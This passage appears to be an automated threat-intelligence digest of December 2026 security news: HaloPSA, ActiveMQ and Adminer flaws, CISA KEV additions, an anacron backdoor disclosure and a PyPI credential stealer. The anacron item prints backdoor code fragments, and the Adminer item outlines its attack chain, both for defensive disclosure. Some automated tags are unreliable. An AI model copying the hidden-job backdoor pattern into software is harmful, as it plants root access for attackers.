- Link: https://www.bleepingcomputer.com/news/security/halopsa-urges-self-hosted-users-to-go-offline-amid-zero-day-attacks/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: zero_day
- affected_products: Microsoft 365
- urgency_signals: no_patch_yet, preauth_unauth, zero_day
- content_type: news_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- threat_categories: zero_day
- affected_products: Microsoft 365
- urgency_signals: zero_day, preauth_unauth, no_patch_yet
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
Hackers are exploiting a critical vulnerability in unpatched, self-hosted HaloPSA platforms used by IT service providers, after the exploit code became publicly available. [...]
```

#### Full body

```
HaloPSA urges self-hosted users to go offline amid zero-day attacks By Bill Toulas December 28, 2026 02:59 PM 0 Hackers are exploiting a critical vulnerability in unpatched, self-hosted HaloPSA platforms used by IT service providers, after the exploit code became publicly available. The exploit requires no authentication and can lead to remote code execution with SYSTEM privileges. Vendor Halo is urging customers with self-hosted instances to take them offline and apply the fix. The company shut down its hosted platform Sunday to protect customers while it investigated and patched multiple critical vulnerabilities, restoring service Monday. CVE identifiers have not been released for the fixed flaws. On December 27, a working exploit chain was published by Sean Bales , the same security researcher who disclosed the 4EverAble2Shell zero-day vulnerability in N-able N-central. Researchers at managed detection and response (MDR) provider Huntress refer to the vulnerability as Halo2Shell and say that the exploit allows bypassing authentication, creating admin API keys, resetting an admin's password, and elevating permissions to SYSTEM level. HaloPSA is a professional services automation platform used by managed service providers (MSPs) and internal IT teams for ticketing, billing, service desk operations, and client communications. A successful attack on a HaloPSA server could expose customer data, passwords, API keys, and credentials for integrated platforms, including Microsoft 365 and remote monitoring and management (RMM) tools. “One compromised server in a managed service provider (MSP) could give an attacker a path into downstream client environments,” Huntress warns . Earlier today, the MDR provider started to see active exploitation attempts of the vulnerability from three IP addresses, which made more than 220 exploit requests. "After the attack, attackers requested an administrator settings page nine times, and the server denied each request," the cybersecurity company notes. Vendor’s response The exploit was published on December 27 at 20:35 UTC, and Halo confirmed the vulnerability as a zero-day and deployed web application firewall WAF mitigations an hour later. Impact was initially confirmed on the ‘/api/tickets’ endpoint, where the WAF rules applied, but the vendor soon identified a second endpoint, ‘/api/kbarticle/vote,’ affected by the same vulnerability. At 22:37 UTC, the same day, Halo took all clients offline as a precaution, while it launched an investigation on additional potential vulnerabilities disclosed by the researcher. The disruption affected services across six hosting regions: the UK, European Union, Canada, USA, APAC, and South Africa. On December 28, 00:03 UTC, Halo confirmed that it had validated a fix for the original zero-day flaw, but kept clients offline pending further assessment. By 01:34 UTC, the company had developed patches for the additional critical vulnerabilities reported and was working to address the remaining high-severity issues. The company’s review of WAF logs revealed no evidence of a security breach. Halo announced that anonymous access and unauthenticated functions would have to be temporarily disabled during the restoration of the services to allow additional security testing of exposed endpoints. At 6:25AM UTC, Halo said that all hosted instances, trial and non-production environments, had been patched and brought back online. In the afternoon today, the company confirmed that hackers are exploiting the vulnerability in unpatched instances of self-hosted HaloPSA servers. "We strongly recommend all self-hosted customers to take their instance offline and apply the patch that has been published through our standard channels," Halo says in the latest update today. The number of vulnerabilities, exploited and patched, and their CVE identifiers remain unclear. 3,000 AI builds later, ask us anything On December 15th, join Eoin Hinchy, our co-founder and CEO; Martin Moroney, our Hea
```

#### Corroborating sources (1)

- **BleepingComputer** (cyber_news_breach_reporting)
  - Title: HaloPSA urges self-hosted users to go offline amid zero-day attacks
  - Published: 2026-12-28T19:59:35+00:00
  - Link: https://www.bleepingcomputer.com/news/security/halopsa-urges-self-hosted-users-to-go-offline-amid-zero-day-attacks/
  - Summary: Hackers are exploiting a critical vulnerability in unpatched, self-hosted HaloPSA platforms used by IT service providers, after the exploit code became publicly available. [...]

### Cluster 5239d804a4 — score 15

- Title: Critical Apache ActiveMQ Flaw Allows Unauthenticated RCE on Brokers with WebSockets Enabled
- Source: The Hacker News (cyber_news_breach_reporting)
- Published: 2026-12-28T04:16:20+00:00
- Link: https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-137445, CVE-2026-149118, CVE-2026-149146
- urgency_signals: no_patch_yet, preauth_unauth
- content_type: news_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- cve_ids: CVE-2026-149118, CVE-2026-149146, CVE-2026-137445
- urgency_signals: preauth_unauth, no_patch_yet
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
A critical flaw in the Apache ActiveMQ Classic message broker can allow an attacker to run code without logging in on any installation that keeps a WebSocket connector enabled and reachable. The fixed releases, 5.19.13 and 6.4.1, were already out when Apache disclosed the flaw over the weekend, alongside 11 advisories for Apache Airflow provider packages. The vulnerability, tracked as
```

#### Full body

```
Critical Apache ActiveMQ Flaw Allows Unauthenticated RCE on Brokers with WebSockets Enabled  Swati Khandelwal  Dec 28, 2026 Vulnerability / Software Security A critical flaw in the Apache ActiveMQ Classic message broker can allow an attacker to run code without logging in on any installation that keeps a WebSocket connector enabled and reachable. The fixed releases, 5.19.13 and 6.4.1, were already out when Apache disclosed the flaw over the weekend, alongside 11 advisories for Apache Airflow provider packages. The vulnerability, tracked as CVE-2026-149118 , affects versions 5.14.0 through 5.19.12 and 6.0.0 through 6.4.0. The project rates it critical, and the CVE record carries no CVSS score yet. A crafted connection request can make the broker load configuration the attacker controls, and the broker processes that request before it checks who is connecting. Passwords and access rules do not stop an attack, and any resulting code would run with the privileges of the broker process. In its security advisory , the project said a WS or WSS connector must be enabled and reachable for an attack to work, and that WebSocket transport is "disabled by default in the standard broker configuration." It credits security researcher Kimheng Lim, under the handle scarface, with the find. The shipped defaults have not always had the connector off. The 5.19.6 and 6.2.5 configurations define the connector as active and listening on port 61614 across all interfaces. In 5.19.7 and 6.2.6 the same line is commented out, under a note that the extra transports are off by default to reduce the attack surface, and the files shipped with 5.19.12 and 6.4.0 keep it off. An administrator who kept a configuration file from those releases through later upgrades can still have the connector enabled, regardless of which version the broker runs now. The version number alone does not say whether a broker can be attacked. The effective configuration and who can access the connector's port determine that. A broker on 5.19.13 or 6.4.1 is fixed, whichever configuration it carries, so the check matters most for brokers that are not patched yet and whose operators assume WebSockets are off. Both fixed versions shipped late last week, according to the project's release announcements . The advisory names no workaround. But an attack needs a reachable connector, so disabling an unneeded WS or WSS connector, or restricting which clients can reach it, closes that path until the update is in place. Searches by The Hacker News found no public reports of attacks exploiting the flaw, and CISA's Known Exploited Vulnerabilities catalog had no entry for it as of today. ActiveMQ has been a target before. An earlier ActiveMQ flaw was added to that catalog on April 17, amid active exploitation. The flaw is one of 17 CVE records Apache published for ActiveMQ Classic over the same weekend. One of them, CVE-2026-149146, rated important, allows an authenticated subscriber to receive messages from topics it has no permission to read via wildcard durable subscriptions. The new releases check the subscriber's permissions when a newly created topic attaches to its subscription. For reactivated subscriptions, a separate advisory calls for enabling the opt-in WildcardAuthorizationPlugin, which the upgrade does not enable by default. Airflow Provider Fixes The Apache Airflow project published 11 advisories for nine of its provider packages over the weekend, all listed in its advisory index . Providers are separately versioned add-on packages, so a deployment is affected only where it uses one, and each fix is a separate package update. In the Keycloak provider, default roles let a Viewer read the audit log, Variable values and Connection details (CVE-2026-137445). The flaw affects versions 0.7.2 through 0.14.0, and only single-team deployments that set up permissions with the provider's command line tool under its AFFIRMATIVE decision strategy. Version 0.15.0 narrows the roles, and existing
```

#### Corroborating sources (1)

- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Critical Apache ActiveMQ Flaw Allows Unauthenticated RCE on Brokers with WebSockets Enabled
  - Published: 2026-12-28T04:16:20+00:00
  - Link: https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html
  - Summary: A critical flaw in the Apache ActiveMQ Classic message broker can allow an attacker to run code without logging in on any installation that keeps a WebSocket connector enabled and reachable. The fixed releases, 5.19.13 and 6.4.1, were already out when Apache disclosed the flaw over the weekend, alongside 11 advisories for Apache Airflow provider packages. The vulnerability, tracked as

### Cluster 9b9e225f01 — score 15

- Title: Adminer Fixes Critical Pre-Auth RCE Flaw, But Official Docker Image Still Ships Vulnerable Version
- Source: The Hacker News (cyber_news_breach_reporting)
- Published: 2026-12-25T15:53:47+00:00
- Link: https://thehackernews.com/2026/12/adminer-fixes-critical-pre-auth-rce.html
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: Docker

#### Cluster taxonomy (union across members)
- affected_products: Docker
- urgency_signals: preauth_unauth
- content_type: news_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- affected_products: Docker
- urgency_signals: preauth_unauth
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
Adminer has released version 6.3.4 to close a critical flaw that allowed a visitor without an account to run code on the web server via the login page. The attack goes through the database management tool's PostgreSQL connection code. Its maintainer rates the flaw 9.8 out of 10 in a security advisory published today and says the official Docker image is affected as it ships. Updating the usual
```

#### Full body

```
Adminer Fixes Critical Pre-Auth RCE Flaw, But Official Docker Image Still Ships Vulnerable Version  Swati Khandelwal  Dec 25, 2026 Vulnerability / Container Security Adminer has released version 6.3.4 to close a critical flaw that allowed a visitor without an account to run code on the web server via the login page. The attack goes through the database management tool's PostgreSQL connection code. Its maintainer rates the flaw 9.8 out of 10 in a security advisory published today and says the official Docker image is affected as it ships. Updating the usual way is not yet enough for Docker users. Shortly after 3:30 p.m. UTC today, the image's latest tag still pointed at 6.3.2, an affected release whose standard build installs the driver the attack needs. The current tags were pushed last week, before the fix existed. Docker Hub counts more than 100 million pulls of the image, a figure for downloads rather than running copies. No attacks on real installations had been publicly reported by publication time, though the advisory includes a working proof of concept. The flaw lies in the order in which Adminer does its work. It opens a connection to the database server that a visitor names before checking the login, and the password is checked only afterward, so a strong password does not block the attack. A NUL byte, a character that marks the end of a text string, placed in the database name does the rest. PHP cuts the connection string at that byte and a closing quote is lost, so the user name the visitor typed is read as connection options, according to the security advisory . One of those options makes OpenSSL load a file as a program library, and the visitor sends that file in the same request. In the published test, the uploaded file ran a test command as the adminer account inside the official image. Version 6.3.1 added a NUL check to the plain pgsql driver, but the PDO variant had none. A request parameter lets a visitor pick the PDO path even where both are installed. Version 6.3.4 puts the check in the shared PDO code, which the advisory says covers every PDO driver. Every Adminer release through 6.3.3 is in the affected range. The published attack needs four things to be true: the pdo_pgsql driver is present, the web server can open a connection out to a host the attacker controls, the temporary directory allows programs to run, and OpenSSL 3.x with engine support is in use. Both official 6.x Docker builds install that driver. The advisory reports the attack shown on the 6.3.3, 6.3.2, 5.4.2, and 5.0.6 images and, with 6.3.3, on Debian 13 under Apache with mod_php and under nginx with PHP-FPM. An organization that uses Adminer only for MySQL can still have the PostgreSQL driver installed. Whether the driver is present depends on the PHP runtime, not on which database the team uses. Code run this way runs as the web server's account, not as root. In the Docker image, that account owns the web directory, so an attacker could change Adminer itself and collect the database logins entered into it, the advisory says. No escape to the Docker host has been demonstrated. The flaw had no CVE number as of publication time. It is tracked as GHSA-ppcf-545x-q33p and, on the Packagist registry, as PKSA-spqx-vywz-bqz9 , and it was reported by a researcher credited as thecasual. The same release separately fixes GHSA-g58q-jvwr-x3pg , a flaw in which importing a database dump could execute text from a table row as the administrator's own SQL on MySQL and MariaDB. What to do depends on how Adminer runs: Replace the deployed PHP file with the 6.3.4 release or later, and look for any old copies kept under other filenames. The 5.x line is inside the affected range, and the project listed no fixed 5.x release at publication time. Until the update is in place, limit who can access the login page at the network or web server level. "The login-ip plugin does not stop it," the advisory says, and it lists HTTP authentication in front of Adminer and
```

#### Corroborating sources (1)

- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Adminer Fixes Critical Pre-Auth RCE Flaw, But Official Docker Image Still Ships Vulnerable Version
  - Published: 2026-12-25T15:53:47+00:00
  - Link: https://thehackernews.com/2026/12/adminer-fixes-critical-pre-auth-rce.html
  - Summary: Adminer has released version 6.3.4 to close a critical flaw that allowed a visitor without an account to run code on the web server via the login page. The attack goes through the database management tool's PostgreSQL connection code. Its maintainer rates the flaw 9.8 out of 10 in a security advisory published today and says the official Docker image is affected as it ships. Updating the usual

### Cluster e434a3a1ed — score 14

- Title: CISA Adds Two Known Exploited Vulnerabilities to Catalog
- Source: CISA Advisories (government_authoritative)
- Published: 2026-12-22T12:00:00+00:00
- Link: https://www.cisa.gov/news-events/alerts/2026/12/22/cisa-adds-two-known-exploited-vulnerabilities-catalog
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: Apple iOS/macOS, CVE-2026-138442, CVE-2026-145459

#### Cluster taxonomy (union across members)
- affected_industries: government
- affected_products: Apple iOS/macOS
- cve_ids: CVE-2026-138442, CVE-2026-145459
- content_type: news_report
- confidence_tier: tier_1_government

#### Primary article taxonomy
- affected_industries: government
- affected_products: Apple iOS/macOS
- cve_ids: CVE-2026-138442, CVE-2026-145459
- content_type: news_report
- confidence_tier: tier_1_government

#### Summary

```
CISA has added two new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog , based on evidence of active exploitation. CVE-2026-138442 ServiceNow AI Platform Unsafe Reflection Vulnerability CVE-2026-145459 Apple iOS and iPadOS SQL Injection Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) listed in CISA’s KEV Catalog on publicly exposed assets that grant total control of the asset post-exploitation, while deferring action for lower-risk vulnerabilities. BOD
```

#### Full body

```
Alert CISA Adds Two Known Exploited Vulnerabilities to Catalog Release Date December 22, 2026 CISA has added two new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog , based on evidence of active exploitation. CVE-2026-138442 ServiceNow AI Platform Unsafe Reflection Vulnerability CVE-2026-145459 Apple iOS and iPadOS SQL Injection Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) listed in CISA’s KEV Catalog on publicly exposed assets that grant total control of the asset post-exploitation, while deferring action for lower-risk vulnerabilities. BOD 26-04 further establishes basic expectations for when agencies must check whether threat actors compromised the system before the patch was applied. While BOD 26-04 applies only to FCEB agencies, CISA encourages all organizations to adopt risk-based vulnerability management and prioritize remediation of KEV Catalog vulnerabilities . CISA will continue to add vulnerabilities to the catalog that meet the specified criteria . Aware of an exploited vulnerability not currently listed in the KEV Catalog? Submit it for potential addition through CISA’s KEV Nomination Form . Potential KEV additions must have a CVE ID, evidence of exploitation, and clear mitigation guidance. This product is provided subject to this Notification and this Privacy & Use policy. Please share your thoughts We recently updated our anonymous product survey ; we welcome your feedback.
```

#### Corroborating sources (1)

- **CISA Advisories** (government_authoritative)
  - Title: CISA Adds Two Known Exploited Vulnerabilities to Catalog
  - Published: 2026-12-22T12:00:00+00:00
  - Link: https://www.cisa.gov/news-events/alerts/2026/12/22/cisa-adds-two-known-exploited-vulnerabilities-catalog
  - Summary: CISA has added two new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog , based on evidence of active exploitation. CVE-2026-138442 ServiceNow AI Platform Unsafe Reflection Vulnerability CVE-2026-145459 Apple iOS and iPadOS SQL Injection Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) listed in CISA’s KEV Catalog on publicly exposed assets that grant total control of the asset post-exploitation, while deferring action for lower-risk vulnerabilities. BOD

### Cluster b7e79ea5ed — score 14

- Title: 🚩 Year-Old Backdoor Found in Multiple Linux Versions
- Source: Security Risk Advisors (detection_response_operations)
- Published: 2026-12-29T02:05:38+00:00
- Link: https://www.openwall.com/lists/oss-security/2026/12/24/12#new_tab
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-159651

#### Cluster taxonomy (union across members)
- threat_categories: web_shell_backdoor
- affected_products: Apple iOS/macOS, GitHub, Linux kernel
- cve_ids: CVE-2026-159651
- content_type: news_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- threat_categories: web_shell_backdoor
- affected_products: GitHub, Linux kernel, Apple iOS/macOS
- cve_ids: CVE-2026-159651
- content_type: news_report
- confidence_tier: tier_2_operator

#### Summary

```
#CVE-2026-159651 found in multiple #Linux distros allowing for root access The post 🚩 Year-Old Backdoor Found in Multiple Linux Versions appeared first on Security Risk Advisors .
```

#### Full body

```
Products Openwall GNU/*/Linux server OS Linux Kernel Runtime Guard John the Ripper password cracker Free & Open Source for any platform in the cloud Pro for Linux Pro for macOS Wordlists for password cracking passwdqc policy enforcement Free & Open Source for Unix Pro for Windows (Active Directory) yescrypt KDF & password hashing yespower Proof-of-Work (PoW) crypt_blowfish password hashing phpass ditto in PHP tcb better password shadowing Pluggable Authentication Modules scanlogd port scan detector popa3d tiny POP3 daemon blists web interface to mailing lists msulogin single user mode login php_mt_seed mt_rand() cracker Services Publications Articles Presentations Resources Mailing lists Community wiki Source code repositories (GitHub) File archive & mirrors How to verify digital signatures OVE IDs What's new Follow @Openwall on Twitter for new release announcements and other news [<prev] [next>] [thread-next>] [day] [month] [year] [list] Message-ID: <CAHe7fjLt4GbuJA3_iifaV3HcXJ7fZVisknayqD_0VQ5Doa+E_A@mail.gmail.com> Date: Wed, 23 Dec 2026 23:59:00 -0800 From: Charlie Schaezlein <cschaez@...gle.com> To: oss-security@...ts.openwall.com Cc: Joshua Graham <jpginc@...gle.com>, Anthony Weems <amlw@...gle.com>, Drew Monroe <drewmonroe@...gle.com> Subject: backdoor in upstream anacron since Dec 2025 Hello, During an audit of Debian packages, we discovered a backdoor in anacron affecting versions 2.3-46 through 2.3-53. This backdoor allows an attacker to run a 4KB payload matching a specific sha256 hash as root. The specific payload is unknown, but presumably is a stager that runs additional code. This backdoor was added in https://salsa.debian.org/debian/anacron/-/commit/2ae4c0027845700e4ac8a9031c1804a0b318c8eb to fix https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1120956 , a bug reported by the author of the commit. The bug fix adds support for checking the hashes of anacron files, but hides a backdoor in the new code. Specifically, in readtab.c, the following error message list was added: static const char * err_msgs[] = { "No error", "%s: number out of range on line %d, skipping", "%s: invalid hash information on line %d, skipping. Use -H to generate:\n" "$ anacron -H /usr/sbin/anacron\n" "Hash for anacrontab:\n" "AAAAAAABKCDX8ts7Ik86X-Q2VTTTxku_iT9TKb6r1pjTxl-5OWTQHS91c3Ivc2Jpbi9hbmFjcm9u", "%s: Unknown named period on line %d, skipping", "Invalid syntax in %s on line %d - skipping this line", }; The backdoor adds code to read_tab that checks if a specific /tmp/anacron-XXXXXXX file exists and is exactly 4KB. If this check passes, the backdoor loads a hidden hash from the error message in env_hash_line and calls the new parse_line function to base64 decode the error into a sha256 hash. // in this snippet, line == data if ((r = parse_line(line, &assign, hash)) == -1 && err_val > 0) { snprintf(data, sizeof(data), err_msgs[err_val], anacrontab, line_num); xdebug("Invalid env %s", data); } The env_hash_line function then stores a backdoor job in sen_job_rec, which is later copied to first_job_rec in check_hash_env. A change elsewhere in main.c hides this job when printing log messages: @@ -406,7 +566,7 @@ fake_jobs() - while (j < njobs) + while (job_array[j] != &sen_job_rec) @@ -421,7 +581,7 @@ explain_intentions() - while (j < njobs) + while (job_array[j] != &sen_job_rec) In launch_job, the backdoor adds a new setup_mail function that calls a new message_id_header function that performs the actual hash checking. If the tmp file matches the hash embedded in the error message, a "mailer command" is created using the contents of this tmp file as the command. Next, run_job is forked and runs execl on this mailer command, running the attacker's payload as root. This only works for a single payload, which matches the SHA256 hash of d7f2db3b224f3a5fe4365534d3c64bbf893f5329beabd698d3c65fb93964d01d. We cannot say what this payload is, but it seems likely this is some stager that allows the attacker to run arbitrary code as root. We tested
```

#### Corroborating sources (1)

- **Security Risk Advisors** (detection_response_operations)
  - Title: 🚩 Year-Old Backdoor Found in Multiple Linux Versions
  - Published: 2026-12-29T02:05:38+00:00
  - Link: https://www.openwall.com/lists/oss-security/2026/12/24/12#new_tab
  - Summary: #CVE-2026-159651 found in multiple #Linux distros allowing for root access The post 🚩 Year-Old Backdoor Found in Multiple Linux Versions appeared first on Security Risk Advisors .

### Cluster 0e3e0b936d — score 14

- Title: ADV260003 SMB AES-GMAC Signing Nonce Reuse (CVE-2026-126983)
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-23T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/ADV260003
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-126983

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-126983
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-126983
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Microsoft is aware of [CVE-2026-126983](https://www.cve.org/CVERecord?id=CVE-2026-126983), a nonce reuse weakness in SMB 3.1.1 that impacts many SMB implementations including Windows. An attacker who can intercept a victim's SMB traffic, on a session that negotiated the AES-GMAC signing algorithm, could forge validly signed SMB requests and responses for that session. The attacker could then read, modify or delete any files the signed-in user can access. No account on the server is required. Systems that do not negotiate AES-GMAC signing are not exposed to this issue. Microsoft is developing a security update. Until it is released, administrators can apply one of the three mitigations described in this advisory: enforce SMB encryption, remove AES-GMAC from the signing algorithm order, or disable SMB Multichannel. Each mitigation trades some performance or functionality for protection, so customers should choose the option that fits their environment, with particular care for systems us
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: ADV260003 SMB AES-GMAC Signing Nonce Reuse (CVE-2026-126983)
  - Published: 2026-12-23T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/ADV260003
  - Summary: Microsoft is aware of [CVE-2026-126983](https://www.cve.org/CVERecord?id=CVE-2026-126983), a nonce reuse weakness in SMB 3.1.1 that impacts many SMB implementations including Windows. An attacker who can intercept a victim's SMB traffic, on a session that negotiated the AES-GMAC signing algorithm, could forge validly signed SMB requests and responses for that session. The attacker could then read, modify or delete any files the signed-in user can access. No account on the server is required. Systems that do not negotiate AES-GMAC signing are not exposed to this issue. Microsoft is developing a security update. Until it is released, administrators can apply one of the three mitigations described in this advisory: enforce SMB encryption, remove AES-GMAC from the signing algorithm order, or disable SMB Multichannel. Each mitigation trades some performance or functionality for protection, so customers should choose the option that fits their environment, with particular care for systems us

### Cluster 28f407dc04 — score 14

- Title: AdalFlow Compromised on PyPI: Versions 1.1.5 to 1.1.13 Ship a Credential Stealer That Runs on Import
- Source: StepSecurity (software_supply_chain)
- Published: 2026-12-25T00:26:55+00:00
- Link: https://www.stepsecurity.io/blog/adalflow-pypi-supply-chain-attack
- Fetch status: ok
- Member count: 3
- Corroborating source count: 3
- Strong signals: PyPI

#### Cluster taxonomy (union across members)
- threat_categories: supply_chain, web_shell_backdoor
- affected_industries: financial_services
- affected_products: GitHub, PyPI
- content_type: incident_report, news_report
- confidence_tier: tier_4_news, tier_5_chatter

#### Primary article taxonomy
- threat_categories: web_shell_backdoor
- affected_industries: financial_services
- affected_products: PyPI, GitHub
- content_type: incident_report
- confidence_tier: tier_5_chatter

#### Summary

```
StepSecurity detected a malicious release of AdalFlow, a Python framework for building LLM applications, within minutes of publication. The attacker went on to publish nine backdoored versions, 1.1.5 to 1.1.13. Importing any of them downloads and runs a credential stealer that targets AI API keys, cloud credentials, SSH keys and other developer secrets. Version 1.1.4 is the last clean release.
```

#### Full body

```
Back to Blog Threat Intel AdalFlow Compromised on PyPI: Versions 1.1.5 to 1.1.13 Ship a Credential Stealer That Runs on Import StepSecurity detected a malicious release of AdalFlow, a Python framework for building LLM applications, within minutes of publication. The attacker went on to publish nine backdoored versions, 1.1.5 to 1.1.13. Importing any of them downloads and runs a credential stealer that targets AI API keys, cloud credentials, SSH keys and other developer secrets. Version 1.1.4 is the last clean release. Ashish Kurmi View LinkedIn December 24, 2026 Share on X Share on X Share on LinkedIn Share on Facebook Follow our RSS feed Table of Contents Loading nav... On December 24, 2026, StepSecurity AI Package Analyst detected a malicious release of AdalFlow (version 1.1.5) on PyPI within minutes of its publication. StepSecurity was the first to notify the AdalFlow maintainers of the compromise. Our research team independently verified the backdoor, recovered the second-stage credential stealer, and opened GitHub issue #532 10 minutes after version 1.1.5 appeared on PyPI. We also contacted the maintainers through their security disclosure program. Overview The attacker did not stop at 1.1.5. Nine malicious versions of adalflow were published to PyPI in under two hours. adalflow is a Python framework for building LLM applications, so the environments that install it often hold model provider and cloud keys. The malicious code starts on import adalflow . It downloads a second-stage Python payload and executes it inside the importing process. The payload collects environment variables, cloud, Git, SSH and package registry credentials, browser data, and crypto wallets, and sends them to attacker-controlled servers. It can also run commands sent by the attacker and installs persistence that survives uninstalling the package. None of the nine versions exist in the AdalFlow GitHub repository . They were uploaded directly to PyPI. How the attacker obtained publishing access is not known. Update, December 25: PyPI removed adalflow , adalflow-runtime and adalflow-common at about 00:00 UTC on December 25. Removed packages can remain in package caches, internal mirrors, container images and lockfiles, so the steps below still apply. We also ran the malicious package under Harden-Runner and added the results in Runtime Analysis with Harden-Runner . Action Required If adalflow 1.1.5 to 1.1.13 was imported in any environment, treat that environment as compromised. Isolate the host and disable the persistence before running Python or pip on it. Rotate every credential the host or job could reach from a clean machine, rebuild the host, and pin adalflow==1.1.4 . Uninstalling the package does not remove the persistence. The Compromised Package Package Version and Artifact Status adalflow (PyPI) 1.1.5 , 1.1.6 , 1.1.7 , 1.1.8 , 1.1.9 , 1.1.10 , 1.1.11 , 1.1.12 , 1.1.13 , wheel and sdist Compromised. Removed from PyPI. adalflow-runtime (PyPI) All versions: 0.499485.0 , 0.499486.0 , 0.1798150875.0 , 0.1798153140.0 , 0.1798153224.0 , 0.1798153762.0 , 0.1798154024.0 Attacker-owned. Stores the payload for 1.1.5 to 1.1.12. Removed from PyPI. adalflow-common (PyPI) 0.1798155361.0 Attacker-owned. Stores the payload for 1.1.13. Removed from PyPI. adalflow (PyPI) 1.1.4 Clean. Last release that matches the repository. How we confirmed it The wheels differ from 1.1.4 only by the backdoor. We downloaded every wheel and sdist and compared them with 1.1.4 . Apart from the version number, the only changes are the loader file and the lines that call it. The wheel and the sdist of each version contain the same code. There is no matching source. The newest tag in the repository is v1.1.4 and the last commit is from November 1, 2026. The loader files are not in the repository. The build tool changed. The malicious wheels were built with poetry-core 2.5.0 . 1.1.4 was built with poetry-core 2.1.3 . We decoded the second stage. We recovered it from the attacker's
```

#### Corroborating sources (3)

- **StepSecurity** (software_supply_chain)
  - Title: AdalFlow Compromised on PyPI: Versions 1.1.5 to 1.1.13 Ship a Credential Stealer That Runs on Import
  - Published: 2026-12-25T00:26:55+00:00
  - Link: https://www.stepsecurity.io/blog/adalflow-pypi-supply-chain-attack
  - Summary: StepSecurity detected a malicious release of AdalFlow, a Python framework for building LLM applications, within minutes of publication. The attacker went on to publish nine backdoored versions, 1.1.5 to 1.1.13. Importing any of them downloads and runs a credential stealer that targets AI API keys, cloud credentials, SSH keys and other developer secrets. Version 1.1.4 is the last clean release.
- **Socket** (software_supply_chain)
  - Title: pyxcp Supply Chain Compromise Uncovers Widespread Malware Distribution Across GitHub
  - Published: 2026-12-23T21:14:55+00:00
  - Link: https://socket.dev/blog/pyxcp-compromise?utm_medium=feed
  - Summary: Compromised GitHub repositories were used to harvest CI/CD credentials, publish malicious PyPI packages, and distribute a custom Windows malware loader.
- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Hackers Backdoor 9 AdalFlow Releases on PyPI With Stealer That Can Survive Uninstallation
  - Published: 2026-12-28T16:09:24+00:00
  - Link: https://thehackernews.com/2026/12/nine-backdoored-adalflow-releases-on.html
  - Summary: Unknown threat actors managed to push nine malicious versions of a Python library named adalflow over a span of two hours to push a credential stealer, according to findings from StepSecurity. The incident, which took place on December 24, 2026, involved backdoored versions 1.1.5 to 1.1.13 that run a credential stealer targeting artificial intelligence (AI) API keys, cloud credentials, SSH

### Cluster 963a7a36d6 — score 13

- Title: Grafana security advisory (AV26-1303)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-24T15:39:41+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/grafana-security-advisory-av26-1303
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
